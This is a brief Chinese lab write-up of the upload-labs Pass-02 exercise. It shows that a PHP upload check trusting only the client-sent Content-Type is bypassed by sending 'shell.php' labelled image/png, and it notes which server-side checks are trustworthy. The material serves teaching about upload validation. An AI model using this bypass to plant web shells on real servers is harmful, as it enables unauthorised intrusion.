# upload-labs Pass-02 MIME 校验绕过

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-02 |
| 校验 | **服务端 `Content-Type`** |
| 目标 | 上传 `.php` |

## 一、源码要点

```php
if ($_FILES['upload_file']['type'] != 'image/jpeg'
 && $_FILES['upload_file']['type'] != 'image/png'
 && $_FILES['upload_file']['type'] != 'image/gif') {
    $msg = "文件类型不正确，请重新上传！";
}
```

**只看了 `$_FILES['type']`——这个值来自 HTTP 请求头，客户端随便填。**

## 二、绕过

**抓包，只改 `Content-Type`，文件名保持 `.php`：**

```
Content-Disposition: form-data; name="upload_file"; filename="shell.php"
Content-Type: image/png
```

**放行即可。**

## 三、原理

| 检查什么 | 可信吗 |
| --- | --- |
| `$_FILES['type']` | ❌ 客户端声明 |
| `finfo_file()` | ✅ 真实内容 |
| `getimagesize()` | ✅ 文件头 |

## 四、一句话

> **校验 `Content-Type` 等于让攻击者自己声明“我是图片”。**
